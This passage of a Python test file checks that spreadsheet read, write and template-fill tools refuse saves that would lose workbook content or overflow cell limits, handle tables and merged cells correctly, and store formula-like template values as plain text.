    assert sheet_values(data)[:3] == [["Item", "Price"], ["Desk", 100], ["Lamp", 75]]
    assert (data["A1"].font.bold, data["A1"].font.color.rgb) == (True, "FF112233")
    assert data["B2"].number_format == "#,##0.00"
    assert data.column_dimensions["A"].width == 41
    assert [str(merged) for merged in data.merged_cells.ranges] == ["A5:B5"]
    assert sheet_values(workbook["Other"]) == [["=SUM(Data!B2:B3)", "note"]]

    with zipfile.ZipFile(io.BytesIO(stored_bytes(fake_client, PATH))) as archive:
        names = archive.namelist()
        (picture,) = [name for name in names if name.startswith("xl/media/")]
        assert PillowImage.open(io.BytesIO(archive.read(picture))).size == (8, 6)
        (chart,) = [name for name in names if re.fullmatch(r"xl/charts/chart\d+\.xml", name)]
        assert "'Data'!$B$2:$B$3" in archive.read(chart).decode("utf-8")


def _workbook_with_a_shape() -> bytes:
    workbook = _workbook(Data=[["{{client}}", 1, 2]])
    _add_picture(workbook["Data"])
    return add_shape(xlsx_bytes(workbook))


def _workbook_with_a_sparkline() -> bytes:
    return add_sparkline(xlsx_bytes(_workbook(Data=[["{{client}}", 1, 2]])))


def _workbook_with_a_slicer() -> bytes:
    return add_slicer(xlsx_bytes(_workbook(Data=[["{{client}}", 1, 2]])))


def _workbook_with_a_threaded_comment() -> bytes:
    workbook = _workbook(Data=[["{{client}}", 1, 2]])
    workbook["Data"]["A1"].comment = Comment("[Threaded comment] Is this right?", "Ann")
    return add_threaded_comment(xlsx_bytes(workbook))


def _workbook_with_a_value_under_merged_cells() -> bytes:
    content = xlsx_bytes(_workbook(Data=[["{{client}}", 1, 2]]))
    return add_sheet_markup(content, merged_cells("B1:C1"))


# The two tools that save an existing workbook.
SAVING_TOOLS = pytest.mark.parametrize(
    ("tool", "arguments"),
    [
        ("excel_write_tool", {"file_path": PATH, "rows": [["new"]]}),
        (
            "excel_fill_template_tool",
            {
                "template_path": PATH,
                "output_path": OUTPUT,
                "values": [{"name": "client", "value": "ACME"}],
            },
        ),
    ],
    ids=["write", "fill"],
)


@SAVING_TOOLS
@pytest.mark.parametrize(
    ("build", "lost"),
    [
        (_workbook_with_a_shape, "shape"),
        (_workbook_with_a_sparkline, "sparkline"),
        (_workbook_with_a_slicer, "slicer"),
        (_workbook_with_a_threaded_comment, "threaded comment"),
        (_workbook_with_a_value_under_merged_cells, "merged"),
    ],
    ids=["shape", "sparkline", "slicer", "threaded-comment", "value-under-merged-cells"],
)
def test_a_workbook_with_content_that_would_be_lost_is_refused(
    patched_storage, fake_client, tool, arguments, build, lost
):
    seed_bytes(fake_client, PATH, build())
    before = snapshot(fake_client)

    text = run_tool(tool, **arguments)

    assert "would be lost" in text
    assert lost in text.lower()
    assert snapshot(fake_client) == before


@SAVING_TOOLS
def test_ranges_that_cover_over_a_million_cells_are_refused_before_they_are_loaded(
    patched_storage, fake_client, tool, arguments
):
    # 600,000 merged cells and a link on 600,000 more: only the sum is over the limit.
    content = add_sheet_markup(
        xlsx_bytes(_workbook(Data=[["{{client}}"]])),
        merged_cells("C1:Z25000") + link("AB1:AY25000"),
    )
    seed_bytes(fake_client, PATH, content)
    before = snapshot(fake_client)
    started = time.process_time()

    text = run_tool(tool, **arguments)

    assert "1,000,000" in text
    assert snapshot(fake_client) == before
    # The refusal takes milliseconds; loading this file takes openpyxl over 20 seconds.
    assert time.process_time() - started < 5


def test_read_answers_for_rows_with_one_empty_cell_in_the_last_column(
    patched_storage, fake_client
):
    def with_wide_empty_rows(xml: str) -> str:
        rows = "".join(
            f'<row r="{number}"><c r="XFD{number}"/></row>' for number in range(2, 20_002)
        )
        last = '<row r="20002"><c r="A20002" t="inlineStr"><is><t>Last</t></is></c></row>'
        return xml.replace("</sheetData>", f"{rows}{last}</sheetData>")

    content = edit_zip(
        xlsx_bytes(_workbook(Data=[["First"]])),
        {"xl/worksheets/sheet1.xml": with_wide_empty_rows},
    )
    seed_bytes(fake_client, PATH, content)

    started = time.process_time()
    text = run_tool("excel_read_tool", file_path=PATH)

    assert "1\tFirst" in text
    # A part of the sheet that was not read must not look like the end of the data.
    assert "20002\tLast" in text or "cell_range" in text
    # Far above what the call needs; without a limit it takes over half a minute.
    assert time.process_time() - started < 20


@SAVING_TOOLS
def test_a_comment_on_over_a_million_cells_is_refused(
    patched_storage, fake_client, tool, arguments
):
    workbook = _workbook(Data=[["{{client}}"]])
    workbook["Data"]["A1"].comment = Comment("Is this right?", "Ann")
    content = edit_zip(
        xlsx_bytes(workbook),
        {
            "xl/comments/comment1.xml": lambda xml: xml.replace(
                'ref="A1"', 'ref="A1:XFD1048576"'
            )
        },
    )
    seed_bytes(fake_client, PATH, content)
    before = snapshot(fake_client)

    text = run_tool(tool, **arguments)

    assert "1,000,000" in text
    assert snapshot(fake_client) == before


def test_write_refuses_a_value_inside_merged_cells(patched_storage, fake_client):
    workbook = _workbook(Data=[["a1", "b1"], ["a2", "b2"]])
    workbook["Data"].merge_cells("B2:C3")
    seed_bytes(fake_client, PATH, xlsx_bytes(workbook))
    before = snapshot(fake_client)

    text = run_tool(
        "excel_write_tool", file_path=PATH, rows=[["x"], ["y"]], start_cell="B2", overwrite=True
    )

    assert "inside merged cells" in text
    assert snapshot(fake_client) == before


@pytest.mark.parametrize(
    ("tool", "arguments", "output", "header"),
    [
        (
            "excel_write_tool",
            {"file_path": PATH, "rows": [["Cost"]], "start_cell": "B1", "overwrite": True},
            PATH,
            "Cost",
        ),
        (
            "excel_write_tool",
            {"file_path": PATH, "rows": [["2026"]], "start_cell": "B1", "overwrite": True},
            PATH,
            "2026",
        ),
        (
            "excel_fill_template_tool",
            {
                "template_path": PATH,
                "output_path": OUTPUT,
                "values": [{"name": "unit", "value": "EUR"}],
            },
            OUTPUT,
            "EUR",
        ),
    ],
    ids=["write-text", "write-number", "fill"],
)
def test_a_changed_table_header_renames_the_table_column(
    patched_storage, fake_client, tool, arguments, output, header
):
    workbook = _workbook(Data=[["Item", "{{unit}}"], ["Desk", 100]])
    workbook["Data"].add_table(Table(displayName="Prices", ref="A1:B2"))
    seed_bytes(fake_client, PATH, xlsx_bytes(workbook))

    run_tool(tool, **arguments)

    data = open_xlsx(fake_client, output)["Data"]
    assert data.tables["Prices"].column_names == ["Item", header]
    # Excel takes only text as a table header, so a number is stored as text here.
    assert data["B1"].value == header


@pytest.mark.parametrize(
    ("tool", "arguments", "output", "expected"),
    [
        (
            "excel_write_tool",
            {"file_path": PATH, "rows": [["new", "2"]]},
            PATH,
            {"A1": "{{client}}", "B1": 1, "A2": "new", "B2": 2},
        ),
        (
            "excel_fill_template_tool",
            {
                "template_path": PATH,
                "output_path": OUTPUT,
                "values": [{"name": "client", "value": "ACME"}],
            },
            OUTPUT,
            {"A1": "ACME", "B1": 1},
        ),
    ],
    ids=["write", "fill"],
)
def test_empty_cells_under_a_link_stay_empty(
    patched_storage, fake_client, tool, arguments, output, expected
):
    content = xlsx_bytes(_workbook(Data=[["{{client}}", 1]]))
    seed_bytes(fake_client, PATH, add_sheet_markup(content, link("A2:B4")))

    run_tool(tool, **arguments)

    # Read-only, because openpyxl otherwise fills the cells under a link itself.
    stored = openpyxl.load_workbook(io.BytesIO(stored_bytes(fake_client, output)), read_only=True)
    cells = [cell for row in stored["Data"].iter_rows() for cell in row if cell.value is not None]
    assert {cell.coordinate: cell.value for cell in cells} == expected


@pytest.mark.parametrize(
    ("tool", "arguments", "expected"),
    [
        (
            "excel_write_tool",
            {"file_path": PATH, "rows": [["item"]], "start_cell": "C1", "overwrite": True},
            "table header",
        ),
        (
            "excel_fill_template_tool",
            {
                "template_path": PATH,
                "output_path": OUTPUT,
                "values": [{"name": "unit", "value": "ITEM"}],
            },
            "table header",
        ),
        (
            "excel_write_tool",
            {"file_path": PATH, "rows": [[""]], "start_cell": "C1", "overwrite": True},
            "table header",
        ),
        (
            "excel_write_tool",
            {"file_path": PATH, "rows": [["Cost"]], "start_cell": "B1", "overwrite": True},
            "used in a formula",
        ),
    ],
    ids=["write-duplicate", "fill-duplicate", "write-empty", "write-used-in-a-formula"],
)
def test_a_table_header_that_would_break_the_workbook_is_refused(
    patched_storage, fake_client, tool, arguments, expected
):
    workbook = _workbook(
        Data=[["Item", "Price", "{{unit}}"], ["Desk", 100, "EUR"]],
        Sums=[["=SUM(Prices[Price])"]],
    )
    workbook["Data"].add_table(Table(displayName="Prices", ref="A1:C2"))
    seed_bytes(fake_client, PATH, xlsx_bytes(workbook))
    before = snapshot(fake_client)

    text = run_tool(tool, **arguments)

    assert expected in text
    assert snapshot(fake_client) == before


@pytest.mark.parametrize("start", [{}, {"start_cell": "A3"}], ids=["append", "start-cell"])
def test_rows_written_directly_under_a_table_become_part_of_it(
    patched_storage, fake_client, start
):
    workbook = _workbook(Data=[["Item", "Price"], ["Desk", 100]])
    workbook["Data"].add_table(
        Table(displayName="Prices", ref="A1:B2", autoFilter=AutoFilter(ref="A1:B2"))
    )
    seed_bytes(fake_client, PATH, xlsx_bytes(workbook))

    run_tool("excel_write_tool", file_path=PATH, rows=[["Lamp", "20"], ["Rug", "30"]], **start)

    data = open_xlsx(fake_client, PATH)["Data"]
    assert sheet_values(data)[2:] == [["Lamp", 20], ["Rug", 30]]
    assert (data.tables["Prices"].ref, data.tables["Prices"].autoFilter.ref) == ("A1:B4", "A1:B4")


@pytest.mark.parametrize("overwrite", [False, True])
def test_rows_under_a_table_with_a_totals_row_are_refused(patched_storage, fake_client, overwrite):
    workbook = _workbook(Data=[["Item", "Price"], ["Desk", 100], ["Total", 100]])
    workbook["Data"].add_table(
        Table(
            displayName="Prices",
            ref="A1:B3",
            totalsRowCount=1,
            autoFilter=AutoFilter(ref="A1:B2"),
        )
    )
    original = seed_bytes(fake_client, PATH, xlsx_bytes(workbook))

    text = run_tool(
        "excel_write_tool", file_path=PATH, rows=[["Lamp", "20"]], overwrite=overwrite
    )

    assert "totals row" in text
    assert "can't add rows" in text
    assert stored_bytes(fake_client, PATH) == original


# ---- fill a template ----


def test_fill_types_values_never_writes_formulas_and_reports_the_leftovers(
    patched_storage, fake_client
):
    workbook = openpyxl.Workbook()
    sheet = workbook.active
    for coordinate, value in {
        "A1": "{{price}}",
        "A2": "{{ day }}",
        "A3": "Client: {{client}}, floor {{floor}}",
        "A4": "{{note}}",
        "A5": '="Hi "&"{{greeting}}"',
        "A6": "{{phone}}",
    }.items():
        sheet[coordinate] = value
    sheet["A1"].number_format = "#,##0.00"
    sheet["A2"].number_format = "dd/mm/yyyy"
    template = seed_bytes(fake_client, TEMPLATE, xlsx_bytes(workbook))

    text = run_tool(
        "excel_fill_template_tool",
        template_path=TEMPLATE,
        output_path=OUTPUT,
        values=[
            {"name": "price", "value": "1200.5"},
            {"name": "day", "value": "2026-12-28"},
            {"name": "client", "value": "ACME"},
            {"name": "floor", "value": "5"},
            {"name": "note", "value": "=1+1"},
            {"name": "greeting", "value": "you"},
        ],
    )

    filled = open_xlsx(fake_client, OUTPUT).active
    cells = [cell for (cell,) in filled["A1:A6"]]
    assert [(cell.value, cell.data_type) for cell in cells] == [
        (1200.5, "n"),
        (datetime(2026, 12, 28), "d"),
        ("Client: ACME, floor 5", "s"),
        ("=1+1", "s"),
        ('="Hi "&"{{greeting}}"', "f"),
        ("{{phone}}", "s"),
    ]
    assert [cell.number_format for cell in cells[:2]] == ["#,##0.00", "dd/mm/yyyy"]
    assert re.search(r"Not filled: greeting, phone(?!,|\w)", text)
    assert stored_bytes(fake_client, TEMPLATE) == template
